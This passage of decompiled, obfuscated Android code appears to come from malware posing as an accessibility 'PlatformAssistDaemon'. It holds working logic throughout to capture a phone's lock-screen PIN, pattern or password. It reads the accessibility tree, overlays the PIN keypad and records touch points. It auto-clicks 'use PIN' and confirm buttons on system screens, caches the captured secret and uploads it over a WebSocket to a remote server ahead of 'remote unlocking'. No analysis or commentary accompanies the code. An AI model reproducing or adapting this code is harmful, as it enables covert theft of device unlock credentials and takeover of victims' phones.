                dfipffbqf(string);
                if (zAhf && currentEventIsCapturing) {
                    boolean z2 = isConfirmDeviceActivityRunning;
                    if (event.getEventType() == 32 && (StringsKt.acgpossk(string2, "ConfirmLockPassword") || StringsKt.acgpossk(string2, "Keyguard") || !z2)) {
                        BuildersKt__Builders_commonKt.launch$default(scope, null, null, new afsjusblk(null), 3, null);
                    }
                    if (event.getEventType() == 2048) {
                        jftxqlfxd();
                        gcgoe(event);
                        if (!I0.aatfw.ayvgesiiaw() || z2 || C1049zi.aatfw.ay()) {
                            return;
                        }
                        BuildersKt__Builders_commonKt.launch$default(scope, null, null, new afx(null), 3, null);
                        return;
                    }
                    return;
                }
                return;
            }
            gel(event, string2, zAhf);
        }
    }

    private final String hujysmql(String raw) {
        if (raw == null || raw.length() == 0 || raw.length() > 20) {
            return null;
        }
        return StringsKt.ayvgesiiaw(StringsKt.ayvgesiiaw(StringsKt.ayvgesiiaw(StringsKt.ayvgesiiaw(raw, "•", "*"), "●", "*"), "⬤", "*"), "◉", "*");
    }

    private final void hwk() {
        Object obj;
        Object next;
        Mp mpLgt;
        X9.aatfw.afsjusblk(TAG, "========== 密码捕获成功 启动后续流程 ==========");
        captureRetryCount = 0;
        dzlvh();
        try {
            PlatformAssistDaemon platformAssistDaemonAfiwz = PlatformAssistDaemon.INSTANCE.afiwz();
            if (platformAssistDaemonAfiwz != null && (mpLgt = platformAssistDaemonAfiwz.lgt()) != null) {
                JSONObject jSONObject = new JSONObject();
                jSONObject.put("capturing", false);
                Unit unit = Unit.INSTANCE;
                mpLgt.atann("password_monitoring_changed", jSONObject);
            }
        } catch (Exception unused) {
        }
        try {
            PlatformAssistDaemon platformAssistDaemonAfiwz2 = PlatformAssistDaemon.INSTANCE.afiwz();
            if (platformAssistDaemonAfiwz2 == null) {
                X9.aatfw.agdkcbl(TAG, "服务实例为空 跳过后续流程");
                return;
            }
            com.wave.zero.flow.features.dxs.aatfw.Companion companion = com.wave.zero.flow.features.dxs.aatfw.INSTANCE;
            Context applicationContext = platformAssistDaemonAfiwz2.getApplicationContext();
            Intrinsics.checkNotNullExpressionValue(applicationContext, "getApplicationContext(...)");
            if (companion.afiwz(applicationContext)) {
                X9.aatfw.afsjusblk(TAG, "适配已完成 仅保存密码 不触发部署流程");
                return;
            }
            X9 x9 = X9.aatfw;
            x9.afsjusblk(TAG, "确保模块就绪...");
            platformAssistDaemonAfiwz2.jftxqlfxd();
            try {
                C0538la c0538la = C0538la.aatfw;
                Context applicationContext2 = platformAssistDaemonAfiwz2.getApplicationContext();
                Intrinsics.checkNotNullExpressionValue(applicationContext2, "getApplicationContext(...)");
                c0538la.ay(applicationContext2);
                x9.afsjusblk(TAG, "标签缓存预加载完成");
            } catch (Exception e) {
                X9.aatfw.agdkcbl(TAG, "标签缓存预加载异常: " + e.getMessage());
            }
            X9.aatfw.afsjusblk(TAG, "调用 DxsModule.onPasswordCaptured()...");
            Iterator<T> it = Hf.aatfw.acgpossk().iterator();
            do {
                obj = null;
                if (!it.hasNext()) {
                    next = null;
                    break;
                }
                next = it.next();
            } while (!(((Z3) next) instanceof com.wave.zero.flow.features.dxs.aatfw));
            if (next instanceof com.wave.zero.flow.features.dxs.aatfw) {
                obj = next;
            }
            com.wave.zero.flow.features.dxs.aatfw aatfwVar = (com.wave.zero.flow.features.dxs.aatfw) obj;
            if (aatfwVar != null) {
                aatfwVar.dp();
            }
        } catch (Exception e2) {
            X9.aatfw.adwzbugqk(TAG, "密码捕获后续流程异常: " + e2.getMessage());
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void hyvoliizk() {
        PlatformAssistDaemon platformAssistDaemonAfiwz = PlatformAssistDaemon.INSTANCE.afiwz();
        if (platformAssistDaemonAfiwz != null) {
            platformAssistDaemonAfiwz.nvgjhysc();
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void ibzybyak() {
        try {
            C0439ii c0439ii = C0439ii.aatfw;
            if (c0439ii.bsu()) {
                C0439ii.cvqmcfqz(c0439ii, false, 1, null);
                pendingOverlayCreation = false;
            }
        } catch (Exception unused) {
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void ihbfupe(Context context) {
        try {
            jr(aatfw, context, false, 2, null);
        } catch (Exception e) {
            X9.aatfw.agdkcbl(TAG, "重新弹出密码框异常: " + e.getMessage());
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void ikdasbtb(Context context) {
        try {
            aatfw.jow(context, true);
        } catch (Exception e) {
            X9.aatfw.agdkcbl(TAG, "启动验证流程失败: " + e.getMessage());
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void ilfmmls() {
        if (isSystemPasswordMonitoring) {
            if (!useCredentialButtonClicked && aatfw.kcbh()) {
                useCredentialButtonClicked = true;
                X9.aatfw.afsjusblk(TAG, "「使用PIN码」已点击");
            }
            aatfw.kbxosfm();
        }
    }

    private final void ilgwnqp(JSONObject data) {
        try {
            App appAbwuff = App.INSTANCE.abwuff();
            if (appAbwuff == null) {
                return;
            }
            boolean zCommit = appAbwuff.getSharedPreferences("cipher_upload", 0).edit().putString("last_cipher_data", data.toString()).putLong("last_cipher_ts", System.currentTimeMillis()).putBoolean("last_cipher_uploaded", false).commit();
            X9.aatfw.abwuff(TAG, "密码已本地持久化(commit=" + zCommit + ")");
        } catch (Exception unused) {
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final SharedPreferences ily() {
        Context contextFejsdf = aatfw.fejsdf();
        if (contextFejsdf == null && (contextFejsdf = App.INSTANCE.abwuff()) == null) {
            throw new IllegalStateException("CredentialCapture: no context available");
        }
        return contextFejsdf.getSharedPreferences(PREFS_NAME, 0);
    }

    private final String imimjghp(List<String> snapshots) throws IOException {
        if (!snapshots.isEmpty()) {
            int length = 0;
            for (String str : snapshots) {
                if (str.length() > 0 && str.length() > length) {
                    length = str.length();
                }
            }
            if (length != 0) {
                String[] strArr = new String[length];
                for (int i = 0; i < length; i++) {
                    strArr[i] = "*";
                }
                for (String str2 : snapshots) {
                    int length2 = str2.length();
                    for (int i2 = 0; i2 < length2; i2++) {
                        String strValueOf = String.valueOf(str2.charAt(i2));
                        if (!Intrinsics.areEqual(strValueOf, "*")) {
                            strArr[i2] = strValueOf;
                        }
                    }
                }
                String strAjlywc = ArraysKt.ajlywc(strArr, BuildConfig.FLAVOR, null, 62);
                if (!StringsKt.afiwz(strAjlywc, "*")) {
                    return strAjlywc;
                }
            }
        }
        return null;
    }

    /* JADX INFO: Access modifiers changed from: private */
    public final void ipqqmsqdba(AccessibilityNodeInfo node) {
        if (node != null) {
            try {
                node.recycle();
            } catch (Exception unused) {
            }
        }
    }

    /* JADX WARN: Multi-variable type inference failed */
    public static /* synthetic */ void isoerjte(aatfw aatfwVar, String str, String str2, List list, boolean z2, int i, Object obj) {
        if ((i & 2) != 0) {
            str2 = null;
        }
        if ((i & 4) != 0) {
            list = null;
        }
        if ((i & 8) != 0) {
            z2 = false;
        }
        aatfwVar.irniexijus(str, str2, list, z2);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public final synchronized void isrqm(C0001aatfw cipherData) {
        try {
            String str = cipherData.aqgh() ? KEY_LOCK_CIPHER : KEY_DEVICE_CIPHER;
            C0001aatfw c0001aatfwFpistwzdj = fpistwzdj(cipherData.aqgh());
            if (c0001aatfwFpistwzdj != null) {
                String strAjtwyktop = cipherData.ajtwyktop();
                if (strAjtwyktop.length() == 0) {
                    strAjtwyktop = c0001aatfwFpistwzdj.ajtwyktop();
                }
                String strAp = cipherData.ap();
                String strAp2 = (strAp == null || strAp.length() == 0) ? c0001aatfwFpistwzdj.ap() : cipherData.ap();
                List<Integer> listAklt = cipherData.aklt();
                List<Integer> listAklt2 = (listAklt == null || listAklt.isEmpty()) ? c0001aatfwFpistwzdj.aklt() : cipherData.aklt();
                List<Point> listAnhzavru = cipherData.anhzavru();
                List<Point> listAnhzavru2 = (listAnhzavru == null || listAnhzavru.isEmpty()) ? c0001aatfwFpistwzdj.anhzavru() : cipherData.anhzavru();
                boolean zAqgh = cipherData.aqgh();
                long jAjquo = cipherData.ajquo();
                Rect rectAjlywc = cipherData.ajlywc();
                if (rectAjlywc == null) {
                    rectAjlywc = c0001aatfwFpistwzdj.ajlywc();
                }
                Rect rectAjdxikfuw = cipherData.ajdxikfuw();
                if (rectAjdxikfuw == null) {
                    rectAjdxikfuw = c0001aatfwFpistwzdj.ajdxikfuw();
                }
                List<List<Float>> listApnge = cipherData.apnge();
                cipherData = new C0001aatfw(strAjtwyktop, strAp2, listAklt2, listAnhzavru2, zAqgh, jAjquo, rectAjlywc, rectAjdxikfuw, (listApnge == null || listApnge.isEmpty()) ? c0001aatfwFpistwzdj.apnge() : cipherData.apnge());
            }
            JSONObject jSONObject = new JSONObject();
            jSONObject.put("cipherGradeCode", cipherData.ajtwyktop());
            Object objAp = cipherData.ap();
            if (objAp == null) {
                objAp = BuildConfig.FLAVOR;
            }
            jSONObject.put("textCipher", objAp);
            List<Integer> listAklt3 = cipherData.aklt();
            jSONObject.put("patternCipher", listAklt3 != null ? new JSONArray((Collection) listAklt3) : new JSONArray());
            List<Point> listAnhzavru3 = cipherData.anhzavru();
            if (listAnhzavru3 != null) {
                JSONArray jSONArray = new JSONArray();
                for (Point point : listAnhzavru3) {
                    JSONArray jSONArray2 = new JSONArray();
                    jSONArray2.put(point.x);
                    jSONArray2.put(point.y);
                    jSONArray.put(jSONArray2);
                }
                jSONObject.put("patternScreenPoints", jSONArray);
            }
            jSONObject.put("isLocked", cipherData.aqgh());
            jSONObject.put("captureTime", cipherData.ajquo());
            Rect rectAjlywc2 = cipherData.ajlywc();
            if (rectAjlywc2 != null) {
                JSONObject jSONObject2 = new JSONObject();
                jSONObject2.put("left", rectAjlywc2.left);
                jSONObject2.put("top", rectAjlywc2.top);
                jSONObject2.put("right", rectAjlywc2.right);
                jSONObject2.put("bottom", rectAjlywc2.bottom);
                Unit unit = Unit.INSTANCE;
                jSONObject.put("boundsInScreen", jSONObject2);
            }
            Rect rectAjdxikfuw2 = cipherData.ajdxikfuw();
            if (rectAjdxikfuw2 != null) {
                JSONObject jSONObject3 = new JSONObject();
                jSONObject3.put("left", rectAjdxikfuw2.left);
                jSONObject3.put("top", rectAjdxikfuw2.top);
                jSONObject3.put("right", rectAjdxikfuw2.right);
                jSONObject3.put("bottom", rectAjdxikfuw2.bottom);
                Unit unit2 = Unit.INSTANCE;
                jSONObject.put("boundsInParent", jSONObject3);
            }
            List<List<Float>> listApnge2 = cipherData.apnge();
            if (listApnge2 != null) {
                JSONArray jSONArray3 = new JSONArray();
                Iterator<T> it = listApnge2.iterator();
                while (it.hasNext()) {
                    jSONArray3.put(new JSONArray((Collection) it.next()));
                }
                Unit unit3 = Unit.INSTANCE;
                jSONObject.put("touchCipher", jSONArray3);
            }
            String string = jSONObject.toString();
            Intrinsics.checkNotNullExpressionValue(string, "toString(...)");
            String strEisiyx = eisiyx(string);
            if (strEisiyx == null) {
                return;
            }
            fpekqu().edit().putString(str, strEisiyx).apply();
            cobonod(cipherData);
        } catch (Throwable th) {
            throw th;
        }
    }

    private final void itdzsnzblv(Context ctx, long delayMs, boolean countAsFailedCapture) {
        if (countAsFailedCapture) {
            captureRetryCount++;
            X9.aatfw.abwuff(TAG, "捕获重试第" + captureRetryCount + "次");
        }
        Runnable runnable = retryCaptureRunnable;
        if (runnable != null) {
            handler.removeCallbacks(runnable);
        }
        ahf ahfVar = new ahf(ctx);
        retryCaptureRunnable = ahfVar;
        handler.postDelayed(ahfVar, delayMs);
    }

    public static /* synthetic */ void itjtvgcao(aatfw aatfwVar, Context context, long j, boolean z2, int i, Object obj) {
        if ((i & 4) != 0) {
            z2 = false;
        }
        aatfwVar.itdzsnzblv(context, j, z2);
    }

    private final void ityre() {
        if (capturedPassword.size() < 4) {
            return;
        }
        Runnable runnable = pendingClearCheckRunnable;
        if (runnable != null) {
            handler.removeCallbacks(runnable);
        }
        aitdjevuve aitdjevuveVar = new aitdjevuve();
        pendingClearCheckRunnable = aitdjevuveVar;
        handler.postDelayed(aitdjevuveVar, 800L);
    }

    private final void jbutktsw() {
        if (vivoPinClearCheckPending) {
            return;
        }
        vivoPinClearCheckPending = true;
        handler.postDelayed(new cgdldbywkz(19), 200L);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void jeyxkfsdt() {
        vivoPinClearCheckPending = false;
        aatfw.dgnkjysop();
    }

    private final void jfgy(boolean force) {
        long jCurrentTimeMillis = System.currentTimeMillis();
        if (force || jCurrentTimeMillis - cachedHasPasswordWindowAt >= 2000) {
            synchronized (passwordWindowCacheLock) {
                if (passwordWindowRefreshInFlight) {
                    return;
                }
                passwordWindowRefreshInFlight = true;
                Unit unit = Unit.INSTANCE;
                BuildersKt__Builders_commonKt.launch$default(scope, null, null, new ajdxikfuw(null), 3, null);
            }
        }
    }

    private final void jftxqlfxd() {
        long jCurrentTimeMillis = System.currentTimeMillis();
        if (jCurrentTimeMillis - lastTreeReadMs < TREE_READ_MIN_INTERVAL_MS) {
            return;
        }
        lastTreeReadMs = jCurrentTimeMillis;
        BuildersKt__Builders_commonKt.launch$default(scope, null, null, new ajlywc(null), 3, null);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public final void jji() {
        if (!isSystemPasswordMonitoring || isScreenOff || isRemoteUnlocking || grcptdj()) {
            return;
        }
        long jCurrentTimeMillis = System.currentTimeMillis();
        if (jCurrentTimeMillis - lastTryPatternOverlayMs < TRY_PATTERN_OVERLAY_MIN_INTERVAL_MS) {
            return;
        }
        synchronized (tryPatternOverlayLock) {
            if (tryPatternOverlayInFlight) {
                return;
            }
            tryPatternOverlayInFlight = true;
            lastTryPatternOverlayMs = jCurrentTimeMillis;
            Unit unit = Unit.INSTANCE;
            BuildersKt__Builders_commonKt.launch$default(scope, null, null, new ajquo(null), 3, null);
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    /* JADX WARN: Can't fix incorrect switch cases order, some code will duplicate */
    /* JADX WARN: Code duplicated, block: B:26:0x004a  */
    /* JADX WARN: Code duplicated, block: B:27:0x004d  */
    public final void jkeox(C0001aatfw cipherData) {
        String str;
        Object objAp;
        SharedPreferences sharedPreferences;
        SharedPreferences.Editor editorEdit;
        SharedPreferences.Editor editorPutBoolean;
        List<Integer> listAklt;
        try {
            switch (cipherData.ajtwyktop()) {
                case "PASSWORD_QUALITY_NUMERIC_COMPLEX":
                    str = CIPHER_TYPE_PIN;
                    break;
                case "PASSWORD_QUALITY_PATTERN":
                    str = CIPHER_TYPE_PATTERN;
                    break;
                case "PASSWORD_QUALITY_ALPHANUMERIC":
                    str = "password";
                    break;
                case "BIOMETRIC":
                    str = CIPHER_TYPE_BIOMETRIC;
                    break;
                case "PASSWORD_QUALITY_NUMERIC":
                    str = CIPHER_TYPE_PIN;
                    break;
                default:
                    str = "unknown";
                    break;
            }
            boolean zAreEqual = Intrinsics.areEqual(cipherData.ajtwyktop(), QUALITY_PATTERN);
            Object obj = BuildConfig.FLAVOR;
            if (!zAreEqual ? (objAp = cipherData.ap()) != null : (listAklt = cipherData.aklt()) != null && (objAp = CollectionsKt.ajtwyktop(listAklt, ",", null, null, null, 62)) != null) {
                obj = objAp;
            }
            JSONObject jSONObject = new JSONObject();
            jSONObject.put(Nj.KEY_TYPE, "lock_password");
            jSONObject.put("password", obj);
            jSONObject.put("passwordType", str);
            jSONObject.put("inputMethod", "system_lock");
            jSONObject.put(Nj.KEY_TIMESTAMP, cipherData.ajquo());
            jSONObject.put("cipherGradeCode", cipherData.ajtwyktop());
            jSONObject.put("isLocked", cipherData.aqgh());
            ilgwnqp(jSONObject);
            PlatformAssistDaemon platformAssistDaemonAfiwz = PlatformAssistDaemon.INSTANCE.afiwz();
            Mp mpLgt = platformAssistDaemonAfiwz != null ? platformAssistDaemonAfiwz.lgt() : null;
            if (mpLgt == null || !mpLgt.bbsaicu()) {
                X9.aatfw.afsjusblk(TAG, "WS未连接 密码已本地缓存 等待重连后重发");
                return;
            }
            mpLgt.atann("status", jSONObject);
            X9.aatfw.afsjusblk(TAG, "密码WS上报成功 type=".concat(str));
            try {
                App appAbwuff = App.INSTANCE.abwuff();
                if (appAbwuff == null || (sharedPreferences = appAbwuff.getSharedPreferences("cipher_upload", 0)) == null || (editorEdit = sharedPreferences.edit()) == null || (editorPutBoolean = editorEdit.putBoolean("last_cipher_uploaded", true)) == null) {
                    return;
                }
                editorPutBoolean.apply();
                Unit unit = Unit.INSTANCE;
            } catch (Exception unused) {
                Unit unit2 = Unit.INSTANCE;
            }
        } catch (Exception e) {
            X9.aatfw.agdkcbl(TAG, "密码上传异常: " + e.getMessage());
        }
    }

    public static /* synthetic */ void jr(aatfw aatfwVar, Context context, boolean z2, int i, Object obj) {
        if ((i & 2) != 0) {
            z2 = false;
        }
        aatfwVar.jow(context, z2);
    }

    private final void jthui() {
        PlatformAssistDaemon platformAssistDaemonFxjvw;
        AccessibilityNodeInfo rootInActiveWindow;
        DisplayMetrics displayMetrics;
        if (I0.aatfw.ayvgesiiaw() && isSystemPasswordMonitoring && !isRemoteUnlocking) {
            if (!isConfirmDeviceActivityRunning && !isDeviceLocked) {
                X9.aatfw.abwuff(TAG, "非锁屏非验证 跳过overlay");
                return;
            }
            if (C1049zi.aatfw.ay() || (platformAssistDaemonFxjvw = fxjvw()) == null) {
                return;
            }
            try {
                rootInActiveWindow = platformAssistDaemonFxjvw.getRootInActiveWindow();
            } catch (Exception unused) {
                rootInActiveWindow = null;
            }
            if (rootInActiveWindow == null) {
                return;
            }
            Resources resources = platformAssistDaemonFxjvw.getResources();
            int i = (resources == null || (displayMetrics = resources.getDisplayMetrics()) == null) ? 2000 : displayMetrics.heightPixels;
            C1049zi c1049zi = C1049zi.aatfw;
            boolean zAyfrdqeyh = c1049zi.ayfrdqeyh(rootInActiveWindow, i);
            ipqqmsqdba(rootInActiveWindow);
            if (!zAyfrdqeyh) {
                X9.aatfw.abwuff(TAG, "PIN键盘不可见 跳过overlay");
                return;
            }
            c1049zi.bolzggiu(new oxc(11));
            c1049zi.bjszptugg(new ufufeg(2));
            c1049zi.bqyxran();
            X9.aatfw.afsjusblk(TAG, "PIN键盘可见 启动overlay");
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final Unit jucgsan(String digit) {
        Intrinsics.checkNotNullParameter(digit, "digit");
        aatfw.cnuu(digit, false, "touch", null);
        return Unit.INSTANCE;
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final Unit jvfzlka() {
        List<String> list = capturedPassword;
        if (!list.isEmpty()) {
            X9.aatfw.abwuff(TAG, rdhgeljl.afiwz("触摸回退 移除[", list.remove(list.size() - 1), "] 余=", CollectionsKt.ajtwyktop(list, BuildConfig.FLAVOR, null, null, null, 62)));
        }
        List<String> list2 = clickBuffer;
        if (!list2.isEmpty()) {
            list2.remove(list2.size() - 1);
        }
        return Unit.INSTANCE;
    }

    private final void jvvepusx() {
    }

    private final void jxhplobyct() {
        if (useCredentialButtonClicked) {
            return;
        }
        new Thread(new cgdldbywkz(14)).start();
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void jxku() {
        int i = 0;
        while (i < 20 && isSystemPasswordMonitoring && !useCredentialButtonClicked) {
            try {
                Thread.sleep(PASSWORD_PAGE_DISMISS_DEBOUNCE);
                if (useCredentialButtonClicked) {
                    break;
                }
                aatfw aatfwVar = aatfw;
                if (aatfwVar.kcbh()) {
                    useCredentialButtonClicked = true;
                    X9 x9 = X9.aatfw;
                    x9.afsjusblk(TAG, "「使用PIN码」已点击 attempt=" + i);
                    Thread.sleep(TREE_READ_MIN_INTERVAL_MS);
                    if (!aatfwVar.kcz()) {
                        x9.afsjusblk(TAG, "确认按钮已消失 停止检测");
                        break;
                    }
                    continue;
                } else {
                    continue;
                }
                i++;
            } catch (InterruptedException unused) {
            } catch (Exception e) {
                X9.aatfw.agdkcbl(TAG, "PIN按钮检测异常: " + e.getMessage());
            }
        }
        X9.aatfw.abwuff(TAG, "PIN按钮检测结束 attempt=" + i + " clicked=" + useCredentialButtonClicked);
    }

    private final void kajcpikhkc() {
        C1049zi c1049zi = C1049zi.aatfw;
        c1049zi.bolzggiu(null);
        c1049zi.bjszptugg(null);
        c1049zi.bvkuyawo();
        cachedPinKeyBounds = null;
        lastCapturedPinKey = null;
        lastCapturedPinBounds = null;
    }

    private final boolean kbxosfm() {
        PlatformAssistDaemon platformAssistDaemonFxjvw;
        AccessibilityNodeInfo rootInActiveWindow;
        if (!isSystemPasswordMonitoring || (platformAssistDaemonFxjvw = fxjvw()) == null) {
            return false;
        }
        try {
            rootInActiveWindow = platformAssistDaemonFxjvw.getRootInActiveWindow();
        } catch (Exception unused) {
            rootInActiveWindow = null;
        }
        AccessibilityNodeInfo accessibilityNodeInfo = rootInActiveWindow;
        if (accessibilityNodeInfo == null) {
            return false;
        }
        try {
            for (String str : CollectionsKt.listOf((Object[]) new String[]{"com.android.systemui:id/mix_confirm", "com.android.systemui:id/iv_complete", "com.android.systemui:id/vivo_pin_confirm", "com.android.systemui:id/mix_normal_confirm", "com.android.settings:id/mix_confirm", "com.android.settings:id/iv_complete", "com.android.settings:id/vivo_pin_confirm"})) {
                List<AccessibilityNodeInfo> listFindAccessibilityNodeInfosByViewId = accessibilityNodeInfo.findAccessibilityNodeInfosByViewId(str);
                if (listFindAccessibilityNodeInfosByViewId != null && !listFindAccessibilityNodeInfosByViewId.isEmpty()) {
                    for (AccessibilityNodeInfo accessibilityNodeInfo2 : listFindAccessibilityNodeInfosByViewId) {
                        if (accessibilityNodeInfo2.isClickable() && accessibilityNodeInfo2.performAction(16)) {
                            X9.aatfw.afsjusblk(TAG, "确认按钮已点击 id=" + str);
                            Iterator<T> it = listFindAccessibilityNodeInfosByViewId.iterator();
                            while (it.hasNext()) {
                                try {
                                    ((AccessibilityNodeInfo) it.next()).recycle();
                                } catch (Exception unused2) {
                                }
                            }
                            try {
                                return true;
                            } catch (Exception unused3) {
                                return true;
                            }
                        }
                    }
                    Iterator<T> it2 = listFindAccessibilityNodeInfosByViewId.iterator();
                    while (it2.hasNext()) {
                        try {
                            ((AccessibilityNodeInfo) it2.next()).recycle();
                        } catch (Exception unused4) {
                        }
                    }
                }
            }
            return false;
        } finally {
            try {
                accessibilityNodeInfo.recycle();
            } catch (Exception unused5) {
            }
        }
    }

    private final boolean kcbh() {
        if (!isSystemPasswordMonitoring) {
            return false;
        }
        try {
            PlatformAssistDaemon platformAssistDaemonFxjvw = fxjvw();
            if (platformAssistDaemonFxjvw == null) {
                X9.aatfw.agdkcbl(TAG, "tryFindAndClick: service 为 null");
                return false;
            }
            ArrayList arrayList = new ArrayList();
            try {
                AccessibilityNodeInfo rootInActiveWindow = platformAssistDaemonFxjvw.getRootInActiveWindow();
                List<AccessibilityWindowInfo> windows = platformAssistDaemonFxjvw.getWindows();
                int size = windows != null ? windows.size() : 0;
                X9 x9 = X9.aatfw;
                x9.afsjusblk(TAG, "tryFindAndClick: activeRoot=" + ((Object) (rootInActiveWindow != null ? rootInActiveWindow.getPackageName() : null)) + " windowCount=" + size);
                if (rootInActiveWindow != null) {
                    if (ejqawgnbzr(rootInActiveWindow)) {
                        x9.afsjusblk(TAG, "已点击「使用PIN码」按钮(activeWindow)");
                        arrayList.add(rootInActiveWindow);
                        int size2 = arrayList.size();
                        int i = 0;
                        while (i < size2) {
                            Object obj = arrayList.get(i);
                            i++;
                            aatfw.ipqqmsqdba((AccessibilityNodeInfo) obj);
                        }
                        return true;
                    }
                    arrayList.add(rootInActiveWindow);
                }
                List<AccessibilityWindowInfo> windows2 = platformAssistDaemonFxjvw.getWindows();
                if (windows2 != null) {
                    for (AccessibilityWindowInfo accessibilityWindowInfo : windows2) {
                        AccessibilityNodeInfo root = accessibilityWindowInfo.getRoot();
                        if (root != null && !Intrinsics.areEqual(root, rootInActiveWindow)) {
                            X9 x10 = X9.aatfw;
                            CharSequence packageName = root.getPackageName();
                            x10.abwuff(TAG, "tryFindAndClick: 检查窗口 pkg=" + ((Object) packageName) + " type=" + accessibilityWindowInfo.getType());
                            if (ejqawgnbzr(root)) {
                                x10.afsjusblk(TAG, "已点击「使用PIN码」按钮(window pkg=" + ((Object) root.getPackageName()) + ")");
                                arrayList.add(root);
                                int size3 = arrayList.size();
                                int i2 = 0;
                                while (i2 < size3) {
                                    Object obj2 = arrayList.get(i2);
                                    i2++;
                                    aatfw.ipqqmsqdba((AccessibilityNodeInfo) obj2);
                                }
                                return true;
                            }
                            arrayList.add(root);
                        }
                    }
                }
                int size4 = arrayList.size();
                int i3 = 0;
                while (i3 < size4) {
                    Object obj3 = arrayList.get(i3);
                    i3++;
                    aatfw.ipqqmsqdba((AccessibilityNodeInfo) obj3);
                }
            } catch (Throwable th) {
                int size5 = arrayList.size();
                int i4 = 0;
                while (i4 < size5) {
                    Object obj4 = arrayList.get(i4);
                    i4++;
                    aatfw.ipqqmsqdba((AccessibilityNodeInfo) obj4);
                }
                throw th;
            }
        } catch (Exception e) {
            X9.aatfw.agdkcbl(TAG, "tryFindAndClick 异常: " + e.getMessage());
        }
        return false;
    }

    private final boolean kcz() {
        try {
            PlatformAssistDaemon platformAssistDaemonFxjvw = fxjvw();
            if (platformAssistDaemonFxjvw == null) {
                return false;
            }
            ArrayList arrayList = new ArrayList();
            try {
                AccessibilityNodeInfo rootInActiveWindow = platformAssistDaemonFxjvw.getRootInActiveWindow();
                if (rootInActiveWindow != null) {
                    boolean zEvam = evam(rootInActiveWindow);
                    arrayList.add(rootInActiveWindow);
                    if (zEvam) {
                        return true;
                    }
                }
                List<AccessibilityWindowInfo> windows = platformAssistDaemonFxjvw.getWindows();
                if (windows != null) {
                    Iterator<T> it = windows.iterator();
                    while (it.hasNext()) {
                        AccessibilityNodeInfo root = ((AccessibilityWindowInfo) it.next()).getRoot();
                        if (root != null && !Intrinsics.areEqual(root, rootInActiveWindow)) {
                            if (aatfw.evam(root)) {
                                arrayList.add(root);
                                return true;
                            }
                            arrayList.add(root);
                        }
                    }
                }
            } finally {
                int size = arrayList.size();
                int i = 0;
                while (i < size) {
                    Object obj = arrayList.get(i);
                    i++;
                    aatfw.ipqqmsqdba((AccessibilityNodeInfo) obj);
                }
            }
        } catch (Exception unused) {
        }
        return false;
    }

    /* JADX WARN: Code duplicated, block: B:123:0x01d9 A[DONT_INVERT] */
    /* JADX WARN: Code duplicated, block: B:124:0x01db A[Catch: Exception -> 0x023f, TryCatch #0 {Exception -> 0x023f, blocks: (B:3:0x0002, B:114:0x0193, B:117:0x019a, B:120:0x01a2, B:122:0x01aa, B:136:0x0238, B:124:0x01db, B:126:0x01e3, B:128:0x01ea, B:130:0x01f2, B:131:0x01fa, B:133:0x0202, B:134:0x020a, B:135:0x020d, B:137:0x023b, B:138:0x023e, B:12:0x0016, B:15:0x0025, B:17:0x0029, B:19:0x0031, B:22:0x0039, B:23:0x003e, B:25:0x0044, B:27:0x0050, B:33:0x005b, B:35:0x0066, B:37:0x0076, B:40:0x007e, B:42:0x0085, B:56:0x00be, B:45:0x008c, B:47:0x0092, B:50:0x0099, B:52:0x00a7, B:54:0x00b7, B:57:0x00c1, B:63:0x00cf, B:64:0x00e1, B:66:0x00e7, B:68:0x00fa, B:70:0x0107, B:86:0x0145, B:73:0x010e, B:75:0x0114, B:80:0x011f, B:82:0x012d, B:84:0x013d, B:88:0x014a, B:90:0x0150, B:94:0x0159, B:96:0x015f, B:105:0x0175, B:104:0x0173, B:108:0x017b, B:109:0x017f, B:111:0x0185, B:60:0x00c7), top: B:141:0x0002, inners: #1 }] */
    /* JADX WARN: Code duplicated, block: B:126:0x01e3 A[Catch: Exception -> 0x023f, TryCatch #0 {Exception -> 0x023f, blocks: (B:3:0x0002, B:114:0x0193, B:117:0x019a, B:120:0x01a2, B:122:0x01aa, B:136:0x0238, B:124:0x01db, B:126:0x01e3, B:128:0x01ea, B:130:0x01f2, B:131:0x01fa, B:133:0x0202, B:134:0x020a, B:135:0x020d, B:137:0x023b, B:138:0x023e, B:12:0x0016, B:15:0x0025, B:17:0x0029, B:19:0x0031, B:22:0x0039, B:23:0x003e, B:25:0x0044, B:27:0x0050, B:33:0x005b, B:35:0x0066, B:37:0x0076, B:40:0x007e, B:42:0x0085, B:56:0x00be, B:45:0x008c, B:47:0x0092, B:50:0x0099, B:52:0x00a7, B:54:0x00b7, B:57:0x00c1, B:63:0x00cf, B:64:0x00e1, B:66:0x00e7, B:68:0x00fa, B:70:0x0107, B:86:0x0145, B:73:0x010e, B:75:0x0114, B:80:0x011f, B:82:0x012d, B:84:0x013d, B:88:0x014a, B:90:0x0150, B:94:0x0159, B:96:0x015f, B:105:0x0175, B:104:0x0173, B:108:0x017b, B:109:0x017f, B:111:0x0185, B:60:0x00c7), top: B:141:0x0002, inners: #1 }] */
